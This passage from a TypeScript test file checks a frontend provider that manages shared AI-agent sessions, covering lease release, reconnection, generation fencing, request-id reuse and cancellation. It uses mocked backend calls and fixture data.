        agentType: "claude_code",
      })
    })
    expect(h.attach.mock.calls.at(-1)?.[1]).toMatchObject({
      shared: { generation: 1, leaseId: "lease-1" },
    })
  })

  it("releases a shared lease on provider teardown without disconnecting", async () => {
    h.isDesktop = false
    h.acpConnectOrAttach.mockResolvedValue(sharedResponse())
    const provider = await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
    })
    provider.unmount()

    await waitFor(() =>
      expect(h.acpReleaseLease).toHaveBeenCalledWith("conn", 1, "lease-1")
    )
    expect(h.acpDisconnect).not.toHaveBeenCalled()
    expect(h.acpTerminateSharedSession).not.toHaveBeenCalled()
  })

  it("does not fall through to process disconnect when unmount lease release fails", async () => {
    h.isDesktop = false
    h.acpConnectOrAttach.mockResolvedValue(sharedResponse())
    h.acpReleaseLease.mockRejectedValueOnce(new Error("release failed"))
    const provider = await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
    })

    provider.unmount()
    await act(async () => {
      await Promise.resolve()
    })

    expect(h.acpReleaseLease).toHaveBeenCalledWith("conn", 1, "lease-1")
    expect(h.acpDisconnect).not.toHaveBeenCalled()
    expect(h.acpTerminateSharedSession).not.toHaveBeenCalled()
  })

  it("terminates only on an explicit shared disconnect", async () => {
    h.isDesktop = false
    h.acpConnectOrAttach.mockResolvedValue(sharedResponse())
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
      await h.actions!.disconnect(TAB, "explicit_user")
    })

    expect(h.acpTerminateSharedSession).toHaveBeenCalledWith("conn", 1)
    expect(h.acpDisconnect).not.toHaveBeenCalled()
  })

  it("threads the current shared guard through mode, configuration, and goal actions", async () => {
    h.isDesktop = false
    h.acpConnectOrAttach.mockResolvedValue(sharedResponse())
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
      await h.actions!.setMode(TAB, "plan")
      await h.actions!.setConfigOption(TAB, "model", "gpt-5")
      await h.actions!.goalControl(TAB, "pause")
    })

    const guard = { generation: 1, leaseId: "lease-1" }
    expect(acpSetModeMock).toHaveBeenCalledWith("conn", "plan", guard)
    expect(acpSetConfigOptionMock).toHaveBeenCalledWith(
      "conn",
      "model",
      "gpt-5",
      guard
    )
    expect(acpGoalControlMock).toHaveBeenCalledWith("conn", "pause", guard)
  })

  it("refuses shared configuration reapply without releasing or reconnecting", async () => {
    h.isDesktop = false
    h.acpConnectOrAttach.mockResolvedValue(sharedResponse())
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
    })
    h.acpConnectOrAttach.mockClear()
    h.acpReleaseLease.mockClear()
    h.acpDisconnect.mockClear()

    let reapplied = true
    await act(async () => {
      reapplied = await h.actions!.reapplyConfig(TAB)
    })

    expect(reapplied).toBe(false)
    expect(h.acpReleaseLease).not.toHaveBeenCalled()
    expect(h.acpDisconnect).not.toHaveBeenCalled()
    expect(h.acpConnectOrAttach).not.toHaveBeenCalled()
  })

  it("keeps the owner attach when the shared subscription is still bound", async () => {
    h.isDesktop = false
    h.acpConnectOrAttach.mockResolvedValue(sharedResponse())
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
    })
    h.attach.mockClear()
    h.acpConnectOrAttach.mockClear()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
    })

    expect(h.acpConnectOrAttach).not.toHaveBeenCalled()
    expect(h.attach).not.toHaveBeenCalled()
  })

  it("re-attaches the stored lease when the owner subscription was dropped", async () => {
    h.isDesktop = false
    h.acpConnectOrAttach.mockResolvedValue(sharedResponse())
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
    })
    const handlers = latestAttachHandlers()
    h.attach.mockClear()
    h.acpConnectOrAttach.mockClear()
    act(() => {
      handlers.onAttachError("oversized_frame", true)
    })

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
    })

    expect(h.acpConnectOrAttach).not.toHaveBeenCalled()
    expect(h.attach).toHaveBeenCalledTimes(1)
    expect(h.attach.mock.calls[0]?.[1]).toMatchObject({
      shared: { generation: 1, leaseId: "lease-1" },
    })
  })

  it("attaches a fresh shared lease after lease_expired clears the store", async () => {
    h.isDesktop = false
    let resolveReconnect!: (response: ReturnType<typeof sharedResponse>) => void
    const reconnectResponse = new Promise<ReturnType<typeof sharedResponse>>(
      (resolve) => {
        resolveReconnect = resolve
      }
    )
    h.acpConnectOrAttach
      .mockResolvedValueOnce(sharedResponse())
      .mockReturnValueOnce(reconnectResponse)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
    })

    act(() => latestAttachHandlers().onDetached("lease_expired"))
    expect(h.store!.getConnection(TAB)).toBeUndefined()

    resolveReconnect(sharedResponse({ leaseId: "lease-fresh" }))
    await waitFor(() => expect(h.attach).toHaveBeenCalledTimes(2))

    expect(h.acpConnectOrAttach).toHaveBeenCalledTimes(2)
    expect(h.attach.mock.calls[1]?.[1]).toMatchObject({
      shared: { generation: 1, leaseId: "lease-fresh" },
    })
  })

  it("retains the event cursor when a shared detach reattaches to the same generation", async () => {
    h.isDesktop = false
    h.acpConnectOrAttach
      .mockResolvedValueOnce(sharedResponse())
      .mockResolvedValueOnce(sharedResponse({ leaseId: "lease-2" }))
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
    })
    h.denormalizeSnapshot.mockReturnValueOnce({
      ...h.denormalizeSnapshot(),
      connectionId: "conn",
      eventSeq: 7,
    })
    hydrateSnapshot(latestAttachHandlers(), {} as LiveSessionSnapshot)

    act(() => latestAttachHandlers().onDetached("lease_expired"))
    await waitFor(() => expect(h.acpConnectOrAttach).toHaveBeenCalledTimes(2))

    expect(h.attach.mock.calls.slice(-1)[0]?.[1]).toMatchObject({
      sinceSeq: 7,
      shared: { generation: 1, leaseId: "lease-2" },
    })
    expect(h.attach.mock.calls.slice(-1)[0]?.[1]).not.toHaveProperty(
      "reconnectMode"
    )
    expect(h.acpConnectOrAttach.mock.calls[1]?.[0].requestId).toBe(
      h.acpConnectOrAttach.mock.calls[0]?.[0].requestId
    )
    expect(h.acpConnectOrAttach.mock.calls[1]?.[0].clientInstanceId).toBe(
      h.acpConnectOrAttach.mock.calls[0]?.[0].clientInstanceId
    )
  })

  it("shared idle detach resumes the session id resolved after a cold connect", async () => {
    // New conversation: connect() has no sessionId. Cursor then advertises
    // resume=false, so a reconnect that still sends externalSessionId=null
    // falls through to session/new and looks like a reconnect storm.
    h.isDesktop = false
    h.acpConnectOrAttach
      .mockResolvedValueOnce(sharedResponse())
      .mockResolvedValueOnce(sharedResponse({ leaseId: "lease-2" }))
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "cursor", "/work", undefined, 42)
    })
    expect(h.acpConnectOrAttach.mock.calls[0]?.[0].externalSessionId).toBeNull()

    h.denormalizeSnapshot.mockReturnValueOnce({
      ...h.denormalizeSnapshot(),
      connectionId: "conn",
      sessionId: "cursor-sess-live",
      eventSeq: 3,
    })
    hydrateSnapshot(latestAttachHandlers(), {} as LiveSessionSnapshot)
    expect(h.store!.getConnection(TAB)?.sessionId).toBe("cursor-sess-live")

    act(() => latestAttachHandlers().onDetached("lease_expired"))
    await waitFor(() => expect(h.acpConnectOrAttach).toHaveBeenCalledTimes(2))

    expect(h.acpConnectOrAttach.mock.calls[1]?.[0].externalSessionId).toBe(
      "cursor-sess-live"
    )
  })

  it("hydrates equal-sequence authoritative shared phase, queue, and active turn", async () => {
    h.isDesktop = false
    h.acpConnectOrAttach.mockResolvedValue(
      sharedResponse({ phase: "bootstrapping" })
    )
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
    })
    h.denormalizeSnapshot.mockReturnValueOnce({
      ...h.denormalizeSnapshot(),
      connectionId: "conn",
      eventSeq: 0,
      sharedSession: {
        generation: 1,
        leaseExpiresAt: "2026-01-01T00:02:00.000Z",
        phase: { phase: "ready" },
        queue: [
          {
            queueItemId: "queue-2",
            enqueueSeq: 2,
            clientMessageId: "message-2",
            visibleText: "next",
            visibleTextTruncated: false,
            attachmentCount: 0,
            submittedAt: "2026-01-01T00:00:02.000Z",
            state: "queued",
          },
        ],
        activeTurn: {
          turnId: "turn-1",
          queueItemId: "queue-1",
          enqueueSeq: 1,
          clientMessageId: "message-1",
          stopRequested: false,
        },
      },
    })

    hydrateSnapshot(latestAttachHandlers(), {
      event_seq: 0,
    } as LiveSessionSnapshot)

    expect(h.store!.getConnection(TAB)?.sharedSession).toMatchObject({
      phase: { phase: "ready" },
      queue: [{ queueItemId: "queue-2" }],
      activeTurn: { turnId: "turn-1" },
      leaseExpiresAt: "2026-01-01T00:02:00.000Z",
    })
  })

  it("keeps newer shared state when an older snapshot merges a latched field", async () => {
    h.isDesktop = false
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
    })
    const newerSharedSession = {
      generation: 1,
      leaseExpiresAt: "2026-01-01T00:03:00.000Z",
      phase: { phase: "closing" as const },
      queue: [],
      activeTurn: null,
    }
    h.denormalizeSnapshot.mockReturnValueOnce({
      ...h.denormalizeSnapshot(),
      connectionId: "conn",
      eventSeq: 2,
      sharedSession: newerSharedSession,
    })
    hydrateSnapshot(latestAttachHandlers(), {
      event_seq: 2,
    } as LiveSessionSnapshot)

    h.denormalizeSnapshot.mockReturnValueOnce({
      ...h.denormalizeSnapshot(),
      connectionId: "conn",
      eventSeq: 1,
      selectorsReady: true,
      sharedSession: {
        generation: 1,
        leaseExpiresAt: "2026-01-01T00:01:00.000Z",
        phase: { phase: "ready" },
        queue: [],
        activeTurn: null,
      },
    })
    hydrateSnapshot(latestAttachHandlers(), {
      event_seq: 1,
    } as LiveSessionSnapshot)

    const connection = h.store!.getConnection(TAB)
    expect(connection?.selectorsReady).toBe(true)
    expect(connection?.lastAppliedSeq).toBe(2)
    expect(connection?.sharedSession).toMatchObject(newerSharedSession)
  })

  it("cold-attaches when a shared detach reconnects to a new generation", async () => {
    h.isDesktop = false
    h.acpConnectOrAttach
      .mockResolvedValueOnce(sharedResponse())
      .mockResolvedValueOnce(
        sharedResponse({ generation: 2, leaseId: "lease-2" })
      )
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
    })
    h.denormalizeSnapshot.mockReturnValueOnce({
      ...h.denormalizeSnapshot(),
      connectionId: "conn",
      eventSeq: 9,
    })
    hydrateSnapshot(latestAttachHandlers(), {} as LiveSessionSnapshot)

    act(() => latestAttachHandlers().onDetached("session_replaced"))
    await waitFor(() => expect(h.acpConnectOrAttach).toHaveBeenCalledTimes(2))

    expect(h.attach.mock.calls.slice(-1)[0]?.[1]).toMatchObject({
      reconnectMode: "cold",
      shared: { generation: 2, leaseId: "lease-2" },
    })
    expect(h.attach.mock.calls.slice(-1)[0]?.[1]).not.toHaveProperty("sinceSeq")
  })

  it("coalesces duplicate shared detach reconnect signals into one broker call", async () => {
    h.isDesktop = false
    let resolveReconnect!: (response: ReturnType<typeof sharedResponse>) => void
    const reconnectResponse = new Promise<ReturnType<typeof sharedResponse>>(
      (resolve) => {
        resolveReconnect = resolve
      }
    )
    h.acpConnectOrAttach
      .mockResolvedValueOnce(sharedResponse())
      .mockReturnValueOnce(reconnectResponse)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
    })
    const handlers = latestAttachHandlers()
    act(() => {
      handlers.onDetached("lease_expired")
      handlers.onDetached("generation_stale")
    })
    await waitFor(() => expect(h.acpConnectOrAttach).toHaveBeenCalledTimes(2))
    resolveReconnect(sharedResponse({ leaseId: "lease-2" }))
    await waitFor(() => expect(h.attach).toHaveBeenCalledTimes(2))
  })

  it("retries a cleanup-complete shared failure with a fresh request id and generation fence", async () => {
    h.isDesktop = false
    h.acpConnectOrAttach
      .mockResolvedValueOnce(
        sharedResponse({
          phase: "failed",
          error: {
            code: "bootstrap_failed",
            retryable: true,
            cleanupComplete: true,
          },
        })
      )
      .mockResolvedValueOnce(
        sharedResponse({ generation: 2, leaseId: "lease-2" })
      )
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
    })
    const originalRequestId = h.acpConnectOrAttach.mock.calls[0]?.[0].requestId

    await act(async () => {
      await h.actions!.reconnect(TAB)
    })

    expect(h.acpReleaseLease).toHaveBeenCalledWith("conn", 1, "lease-1")
    expect(h.acpConnectOrAttach.mock.calls[1]?.[0]).toMatchObject({
      retryFailedGeneration: 1,
    })
    expect(h.acpConnectOrAttach.mock.calls[1]?.[0].requestId).not.toBe(
      originalRequestId
    )
    expect(h.store!.getConnection(TAB)?.sharedSession).toMatchObject({
      generation: 2,
      leaseId: "lease-2",
    })
  })

  it("mints a fresh shared request id when a draft folder or agent changes", async () => {
    h.isDesktop = false
    await mountProvider()
    const draft = "new-tab"

    await act(async () => {
      await h.actions!.connect(draft, "claude_code", "/work")
    })
    const firstId = h.acpConnectOrAttach.mock.calls[0]?.[0].requestId

    await act(async () => {
      await h.actions!.connect(draft, "claude_code", "/other")
    })
    const afterFolderChange = h.acpConnectOrAttach.mock.calls[1]?.[0].requestId
    expect(afterFolderChange).not.toBe(firstId)

    await act(async () => {
      await h.actions!.connect(draft, "codex", "/other")
    })
    expect(h.acpConnectOrAttach.mock.calls[2]?.[0].requestId).not.toBe(
      afterFolderChange
    )
  })

  it("reuses the shared request id when a draft reconnects with the same folder and agent", async () => {
    h.isDesktop = false
    await mountProvider()
    const draft = "new-tab"

    await act(async () => {
      await h.actions!.connect(draft, "claude_code", "/work")
    })
    const originalRequestId = h.acpConnectOrAttach.mock.calls[0]?.[0].requestId
    await act(async () => {
      await h.actions!.disconnect(draft, "connection_superseded")
    })
    h.acpConnectOrAttach.mockClear()

    await act(async () => {
      await h.actions!.connect(draft, "claude_code", "/work")
    })

    expect(h.acpConnectOrAttach).toHaveBeenCalledTimes(1)
    expect(h.acpConnectOrAttach.mock.calls[0]?.[0].requestId).toBe(
      originalRequestId
    )
  })

  it("retries a shared config conflict once with a fresh request id", async () => {
    h.isDesktop = false
    const conflict = {
      code: "shared_session_config_conflict",
      message:
        "shared session configuration conflicts with connection d4cae8e7-d85f-4c92-82a2-c2eb3315d561",
    }
    h.acpConnectOrAttach
      .mockRejectedValueOnce(conflict)
      .mockResolvedValueOnce(
        sharedResponse({ connectionId: "conn-retry", leaseId: "lease-2" })
      )
    await mountProvider()

    await act(async () => {
      await h.actions!.connect("new-tab", "claude_code", "/work")
    })

    expect(h.acpConnectOrAttach).toHaveBeenCalledTimes(2)
    expect(h.acpConnectOrAttach.mock.calls[1]?.[0].requestId).not.toBe(
      h.acpConnectOrAttach.mock.calls[0]?.[0].requestId
    )
    expect(h.store!.getConnection("new-tab")?.sharedSession).toMatchObject({
      leaseId: "lease-2",
      connectRequestId: h.acpConnectOrAttach.mock.calls[1]?.[0].requestId,
    })
    await act(async () => {
      await h.actions!.sendPrompt("new-tab", [{ type: "text", text: "hello" }])
    })
    expect(acpPromptMock.mock.calls.at(-1)?.[6]).toMatchObject({
      leaseId: "lease-2",
      clientInstanceId:
        h.acpConnectOrAttach.mock.calls[1]?.[0].clientInstanceId,
    })
    expect(h.pushAlert).not.toHaveBeenCalled()
  })

  it("does not retry a shared config conflict more than once", async () => {
    h.isDesktop = false
    const conflict = {
      code: "shared_session_config_conflict",
      message:
        "shared session configuration conflicts with connection d4cae8e7-d85f-4c92-82a2-c2eb3315d561",
    }
    h.acpConnectOrAttach.mockRejectedValue(conflict)
    await mountProvider()

    await act(async () => {
      await expect(
        h.actions!.connect("new-tab", "claude_code", "/work")
      ).rejects.toMatchObject(conflict)
    })

    expect(h.acpConnectOrAttach).toHaveBeenCalledTimes(2)
    expect(h.acpConnectOrAttach.mock.calls[1]?.[0].requestId).not.toBe(
      h.acpConnectOrAttach.mock.calls[0]?.[0].requestId
    )
  })

  it("does not retry a shared failure until cleanup completes", async () => {
    h.isDesktop = false
    h.acpConnectOrAttach.mockResolvedValue(
      sharedResponse({
        phase: "failed",
        error: {
          code: "bootstrap_failed",
          retryable: true,
          cleanupComplete: false,
        },
      })
    )
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
    })

    await expect(h.actions!.reconnect(TAB)).resolves.toBe(false)
    expect(h.acpConnectOrAttach).toHaveBeenCalledTimes(1)
    expect(h.acpReleaseLease).not.toHaveBeenCalled()
  })

  it("guards shared cancellation and queued-item cancellation with the active lease", async () => {
    h.isDesktop = false
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
    })
    h.denormalizeSnapshot.mockReturnValueOnce({
      ...h.denormalizeSnapshot(),
      connectionId: "conn",
      eventSeq: 1,
      sharedSession: {
        generation: 1,
        leaseExpiresAt: "2026-01-01T00:01:00.000Z",
        phase: { phase: "ready" },
        queue: [],
        activeTurn: {
          turnId: "turn-7",
          queueItemId: "queue-7",
          enqueueSeq: 7,
          clientMessageId: null,
          stopRequested: false,
        },
      },
    })
    hydrateSnapshot(latestAttachHandlers(), {} as LiveSessionSnapshot)

    await act(async () => {
      await h.actions!.cancel(TAB)
      await h.actions!.cancelQueuedPrompt(TAB, "queue-9")
    })

    expect(h.acpCancel).toHaveBeenCalledWith("conn", {
      generation: 1,
      leaseId: "lease-1",
      turnId: "turn-7",
    })
    expect(h.acpCancelQueuedPrompt).toHaveBeenCalledWith("conn", "queue-9", {
      generation: 1,
      leaseId: "lease-1",
    })
  })

  it("sends prompt and interactive shared mutations with their generation and lease", async () => {
    h.isDesktop = false
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
      await h.actions!.sendPrompt(TAB, [{ type: "text", text: "hello" }])
      await h.actions!.respondPermission(TAB, "permission-1", "allow")
      await h.actions!.answerQuestion(TAB, "question-1", {
        answers: [],
        declined: false,
      })
      await h.actions!.answerPlanApproval(TAB, "approval-1", {
        decision: "approve",
      })
    })

    expect(acpPromptMock).toHaveBeenCalledWith(
      "conn",
      [{ type: "text", text: "hello" }],
      null,
      null,
      null,
      expect.anything(),
      expect.objectContaining({
        generation: 1,
        leaseId: "lease-1",
        clientInstanceId: expect.any(String),
        clientRequestId: expect.any(String),
      }),
      null
    )
    expect(acpRespondPermissionMock).toHaveBeenCalledWith(
      "conn",
      "permission-1",
      "allow",
      { generation: 1, leaseId: "lease-1" }
    )
    expect(acpAnswerQuestionMock).toHaveBeenCalledWith(
      "conn",
      "question-1",
      { answers: [], declined: false },
      { generation: 1, leaseId: "lease-1" }
    )
    expect(acpAnswerPlanApprovalMock).toHaveBeenCalledWith(
      "conn",
      "approval-1",
      { decision: "approve" },
      { generation: 1, leaseId: "lease-1" }
    )
  })

  it("uses one prompt request id per logical client message", async () => {
    h.isDesktop = false
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
      await h.actions!.sendPrompt(TAB, [{ type: "text", text: "first" }], {
        clientMessageId: "message-first",
      })
      await h.actions!.sendPrompt(TAB, [{ type: "text", text: "first" }], {
        clientMessageId: "message-first",
      })
      await h.actions!.sendPrompt(TAB, [{ type: "text", text: "second" }], {
        clientMessageId: "message-second",
      })
    })

    const requestId = (call: number) =>
      acpPromptMock.mock.calls[call]?.[6]?.clientRequestId
    expect(requestId(1)).toBe(requestId(0))
    expect(requestId(2)).not.toBe(requestId(0))
    expect(requestId(0)).not.toBe(
      h.acpConnectOrAttach.mock.calls[0]?.[0].requestId
    )
  })

  it("releases a busy shared preview tab instead of retaining its lease", async () => {
    h.isDesktop = false
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
    })
    emitAcpEvent(latestAttachHandlers(), {
      seq: 1,
      connection_id: "conn",
      type: "status_changed",
      status: "prompting",
    })

    await act(async () => {
      await h.actions!.disconnectIfIdle(TAB)
    })

    expect(h.acpReleaseLease).toHaveBeenCalledWith("conn", 1, "lease-1")
    expect(h.acpDisconnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)).toBeUndefined()
  })

  it("cold-reattaches instead of surfacing a stale shared turn error", async () => {
    h.isDesktop = false
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
    })
    h.denormalizeSnapshot.mockReturnValueOnce({
      ...h.denormalizeSnapshot(),
      connectionId: "conn",
      eventSeq: 1,
      sharedSession: {
        generation: 1,
        leaseExpiresAt: "2026-01-01T00:01:00.000Z",
        phase: { phase: "ready" },
        queue: [],
        activeTurn: {
          turnId: "turn-7",
          queueItemId: "queue-7",
          enqueueSeq: 7,
          clientMessageId: null,
          stopRequested: false,
        },
      },
    })
    hydrateSnapshot(latestAttachHandlers(), {} as LiveSessionSnapshot)
    h.acpCancel.mockRejectedValueOnce({
      code: "stale_turn",
      message: "turn is already settled",
    })

    await expect(h.actions!.cancel(TAB)).resolves.toBeUndefined()
    expect(h.attach.mock.calls.slice(-1)[0]?.[1]).toEqual({
      reconnectMode: "cold",
      shared: { generation: 1, leaseId: "lease-1" },
    })
  })

  it("keeps the shared owner attached after turn complete when legacy touch is fenced", async () => {
    vi.useFakeTimers()
    try {
      h.isDesktop = false
      await mountProvider()
      await act(async () => {
        await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
      })
      const detach = (
        h.attach.mock.results[0]?.value as {
          detach: ReturnType<typeof vi.fn>
        }
      )?.detach
      const handlers = latestAttachHandlers()
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "conn",
        type: "status_changed",
        status: "prompting",
      })
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "conn",
        type: "turn_complete",
        session_id: "sess",
        stop_reason: "end_turn",
        mark_awaiting_reply: false,
      })
      expect(h.store!.getConnection(TAB)?.status).toBe("connected")

      act(() => {
        h.actions!.setActiveKey(TAB)
        h.actions!.registerOpenTabKeys(new Set([TAB]))
      })
      acpTouchConnectionMock.mockResolvedValue(false)

      await act(async () => {
        await vi.advanceTimersByTimeAsync(CONNECTION_KEEPALIVE_INTERVAL_MS)
      })

      expect(acpTouchConnectionMock).not.toHaveBeenCalled()
      expect(detach).not.toHaveBeenCalled()
      expect(h.store!.getConnection(TAB)?.status).toBe("connected")
      expect(h.store!.getConnection(TAB)?.sharedSession).toMatchObject({
        generation: 1,
        leaseId: "lease-1",
      })
    } finally {
      vi.useRealTimers()
    }
  })
})

function makeSummary(
  overrides: Partial<DbConversationSummary> & { id: number }
): DbConversationSummary {
  return {
    folder_id: 1,
    title: null,
    title_locked: false,
    auto_title_finalized: false,
    agent_type: "claude_code",
    status: "in_progress",
    awaiting_reply_token: null,
    kind: "regular",
    model: null,
    git_branch: null,
    external_id: null,
    message_count: 0,
    child_count: 0,
    created_at: "2026-01-01T00:00:00.000Z",
    updated_at: "2026-01-01T00:00:00.000Z",
    pinned_at: null,
    parent_id: null,
    parent_tool_use_id: null,
    delegation_call_id: null,
    ...overrides,
  }
}

beforeEach(() => {
  __resetTransferFencesForTests()
  h.attach.mockClear()
  h.store = null
  h.eventStreamValue = h.stream
  h.isDesktop = true
  h.reconnectListeners.clear()
  h.subscribeHandlers.clear()
  h.subscribe.mockClear()
  h.rafQueue.length = 0
  h.buildDelegationSeedEnvelopes.mockClear()
  h.acpGetAgentStatus.mockReset()
  h.acpFindConnectionForConversation.mockReset()
  h.acpConnect.mockReset()
  h.acpConnectOrAttach.mockReset()
  h.acpDisconnect.mockReset()
  h.acpReleaseLease.mockReset()
  h.acpTerminateSharedSession.mockReset()
  h.acpCancel.mockReset()
  h.acpCancel.mockResolvedValue(undefined)
  h.acpCancelQueuedPrompt.mockReset()
  h.acpCancelQueuedPrompt.mockResolvedValue(undefined)
  h.acpGetSessionSnapshot.mockReset()
  h.acpGetDesktopDeliveryCapabilities.mockReset()
  h.denormalizeSnapshot.mockReset()
  h.pushAlert.mockReset()
  h.recordFrontendTurnTrace.mockReset()
  acpPromptMock.mockReset()
  acpPromptMock.mockResolvedValue(undefined)
  acpAnswerQuestionMock.mockReset()
  acpAnswerQuestionMock.mockResolvedValue(undefined)
  acpAnswerPlanApprovalMock.mockReset()
  acpAnswerPlanApprovalMock.mockResolvedValue(undefined)
  acpSetModeMock.mockReset()
  acpSetModeMock.mockResolvedValue(undefined)
  acpSetConfigOptionMock.mockReset()
  acpSetConfigOptionMock.mockResolvedValue(undefined)
  acpGoalControlMock.mockReset()
  acpGoalControlMock.mockResolvedValue(undefined)
  acpRespondPermissionMock.mockReset()
  acpRespondPermissionMock.mockResolvedValue(undefined)
  acpTouchConnectionMock.mockReset()
  acpTouchConnectionMock.mockResolvedValue(true)
  h.tCalls.length = 0
  resetAppWorkspaceStore()
  useAppWorkspaceStore
    .getState()
    .applyConversationUpsert(makeSummary({ id: 2 }))
  __resetStreamingConfigForProviderTests()
  __setHoldIngestorFlushForTests(false)
  __resetPublishedConnectionMapsCount()
  __resetWritableConnectionsCloneCount()
  // Durable delivery-failure flag must not leak across tests.
  try {
    sessionStorage.removeItem("codeg.desktopAcpDeliveryFailed")
  } catch {
    // ignore
  }
  vi.stubGlobal("requestAnimationFrame", (cb: FrameRequestCallback) => {
    h.rafQueue.push(cb)
    return h.rafQueue.length
  })
  vi.stubGlobal("cancelAnimationFrame", (id: number) => {
    if (id > 0 && id <= h.rafQueue.length) {
      h.rafQueue[id - 1] = () => {}
    }
  })
  h.denormalizeSnapshot.mockReturnValue({
    connectionId: "owner-conn",
    conversationId: null,
    status: "connected",
    hasPrompted: false,
    sessionId: null,
    modes: null,
    configOptions: null,
    availableCommands: null,
    usage: null,
    promptSuggestion: null as string | null,
    remoteControl: null as { session_url: string | null } | null,
    liveMessage: null,
    pendingPermission: null,
    pendingAskQuestion: null,
    pendingUserMessage: null,
    promptCapabilities: null,
    selectorsReady: false,
    supportsFork: false,
    configStale: false,
    configStaleKind: null,
    lastError: null,
    lastErrorCode: null,
    lastErrorLevel: "error",
    eventSeq: 0,
    activeDelegations: [],
    toolWatchdogProjections: {},
    delegationRoute: null,
    delegatedChildren: [],
  })
  // Agent is installed + available so the connect preflight passes.
  h.acpGetAgentStatus.mockResolvedValue({
    agent_type: "claude_code",
    enabled: true,
    available: true,
    installed_version: "1.0.0",
    host_tools_agent_mode: false,
    is_acp_adapter: true,
  })
  h.acpConnect.mockResolvedValue("spawned-conn")
  h.acpConnectOrAttach.mockResolvedValue(sharedResponse())
  h.acpReleaseLease.mockResolvedValue(undefined)
  h.acpTerminateSharedSession.mockResolvedValue(undefined)
  h.acpDisconnect.mockResolvedValue(undefined)
  h.acpGetSessionSnapshot.mockResolvedValue(null)
  h.acpGetDesktopDeliveryCapabilities.mockResolvedValue({
    mode: "batched",
    flags: {
      desktop_acp_event_batching: true,
      incremental_live_transcript: false,
      deferred_streaming_rich_content: false,
    },
    perf_replay_available: true,
    failure_event: "acp://delivery-failed",
  })
  h.acpTouchConnection.mockReset()
  // Default: the backend still holds every connection under test. The liveness
  // probe treats `false` as "gone", so a default of `undefined` would settle
  // healthy connections in unrelated suites.
  h.acpTouchConnection.mockResolvedValue(true)
  h.acpCancel.mockReset()
  h.acpCancel.mockResolvedValue(undefined)
  h.acpCursorTrustWorkspace.mockReset()
  h.tCalls.length = 0
  h.toastWarning.mockClear()
  h.toastError.mockClear()
  h.toastInfo.mockClear()
  h.toastDismiss.mockClear()
  h.recordAlert.mockClear()
  h.playEventSound.mockClear()
  h.openSettingsWindow.mockClear()
})

function latestAttachHandlers(): AttachHandlers {
  const call = h.attach.mock.calls[h.attach.mock.calls.length - 1]
  expect(call).toBeTruthy()
  if (!call) throw new Error("expected attach handlers")
  return call[2]
}

function emitAcpEvent(handlers: AttachHandlers, envelope: EventEnvelope) {
  act(() => {
    handlers.onEvent(envelope)
  })
}

function hydrateSnapshot(
  handlers: AttachHandlers,
  snapshot: LiveSessionSnapshot
) {
  act(() => {
    handlers.onSnapshot(snapshot, snapshot.event_seq)
  })
}

async function connectCodex(conversationId: number) {
  h.acpFindConnectionForConversation.mockResolvedValue(null)
  await mountProvider()
  await act(async () => {
    await h.actions!.connect(
      TAB,
      "codex",
      "/tmp/x",
      "codex-session",
      conversationId
    )
  })
  const handlers = latestAttachHandlers()
  emitAcpEvent(handlers, {
    seq: 1,
    connection_id: "spawned-conn",
    type: "status_changed",
    status: "prompting",
    received_at: 10,
  })
  return handlers
}

describe("Codex estimated request usage", () => {
  it("publishes one notification after committing an estimated sample", async () => {
    const conversationId = 4_210
    const handlers = await connectCodex(conversationId)
    const committedSampleCounts: number[] = []
    const unsubscribe = subscribeRequestUsage(() => {
      committedSampleCounts.push(
        h.store!.getConnection(TAB)?.requestUsage?.sampleCount ?? -1
      )
    })

    try {
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "content_delta",
        text: "abcd",
        received_at: 100,
      })
      emitAcpEvent(handlers, {
        seq: 3,
        connection_id: "spawned-conn",
        type: "usage_update",
        used: 10,
        size: 100,
        received_at: 1_100,
      })
    } finally {
      unsubscribe()
    }

    expect(committedSampleCounts).toEqual([1])
  })

  it("settles root output at a plain usage_update using ingest duration", async () => {
    const conversationId = 4_201
    const handlers = await connectCodex(conversationId)
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "abcd",
      received_at: 100,
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
